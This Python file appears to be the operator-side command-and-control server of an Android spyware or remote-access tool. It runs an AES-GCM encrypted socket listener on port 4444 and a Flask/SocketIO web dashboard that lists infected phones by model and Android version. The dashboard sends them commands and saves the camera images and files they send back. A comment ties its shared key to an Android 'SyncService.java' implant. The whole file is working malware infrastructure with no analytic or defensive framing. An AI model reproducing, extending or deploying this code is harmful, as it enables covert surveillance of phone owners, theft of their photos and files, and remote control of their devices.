import base64, hashlib, os, socket, struct, threading, time
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from flask import Flask, render_template
from flask_socketio import SocketIO, emit

# لازم يكون نفس الـ PSK اللي في SyncService.java
PSK = b"NyxPremium2024SuperSecretKey" 
KEY = hashlib.sha256(PSK).digest()
AES = AESGCM(KEY)

C2_HOST, C2_PORT = "0.0.0.0", 4444
WEB_HOST, WEB_PORT = "0.0.0.0", 8080

app = Flask(__name__)
app.config["SECRET_KEY"] = "nyx_secret"
sio = SocketIO(app, cors_allowed_origins="*", async_mode="eventlet")

clients = {}
lock = threading.Lock()

def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk: raise ConnectionError("closed")
        buf += chunk
    return buf

def send_enc(sock, msg):
    nonce = os.urandom(12)
    ct = AES.encrypt(nonce, msg.encode(), None)
    payload = nonce + ct
    sock.sendall(struct.pack(">I", len(payload)) + payload)

def recv_dec(sock):
    ln = struct.unpack(">I", recv_exact(sock, 4))[0]
    payload = recv_exact(sock, ln)
    return AES.decrypt(payload[:12], payload[12:], None).decode("utf-8", "ignore")

def c2_server_thread():
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((C2_HOST, C2_PORT))
    srv.listen(10)
    print(f"[*] C2 Payload Listener on {C2_PORT}")
    while True:
        c, addr = srv.accept()
        cid = f"{addr[0]}:{addr[1]}"
        with lock: clients[cid] = {"sock": c, "model": "Unknown"}
        sio.emit("client_new", {"id": cid})
        threading.Thread(target=client_reader, args=(cid, c), daemon=True).start()

def client_reader(cid, sock):
    try:
        while True:
            line = recv_dec(sock)
            if line.startswith("HELLO|"):
                parts = line.split("|")
                model = f"{parts[1]} (Android {parts[2]})"
                with lock: clients[cid]["model"] = model
                sio.emit("client_update", {"id": cid, "model": model})
            elif "|" in line:
                tag, b64 = line.split("|", 1)
                if tag in ["CAMERA_DATA", "FILE_DATA"]:
                    ext = ".jpg" if tag == "CAMERA_DATA" else ".bin"
                    filename = f"dl_{tag}_{int(time.time())}{ext}"
                    with open(filename, "wb") as f:
                        f.write(base64.b64decode(b64))
                    sio.emit("client_out", {"id": cid, "type": tag, "text": f"File saved on server: {filename}"})
                else:
                    try: txt = base64.b64decode(b64).decode("utf-8", "ignore")
                    except: txt = b64
                    sio.emit("client_out", {"id": cid, "type": tag, "text": txt})
    except:
        pass
    finally:
        with lock: clients.pop(cid, None)
        sio.emit("client_gone", {"id": cid})
        sock.close()

@app.route("/")
def index(): return render_template("index.html")

@sio.on("send_cmd")
def on_cmd(data):
    cid, cmd = data["id"], data["cmd"]
    with lock: c = clients.get(cid)
    if c:
        try:
            send_enc(c["sock"], cmd)
            sio.emit("client_out", {"id": cid, "type": "SENT", "text": cmd})
        except Exception as e:
            sio.emit("client_out", {"id": cid, "type": "ERR", "text": str(e)})

if __name__ == "__main__":
    threading.Thread(target=c2_server_thread, daemon=True).start()
    print(f"[*] Dashboard running at http://{WEB_HOST}:{WEB_PORT}")
    sio.run(app, host=WEB_HOST, port=WEB_PORT)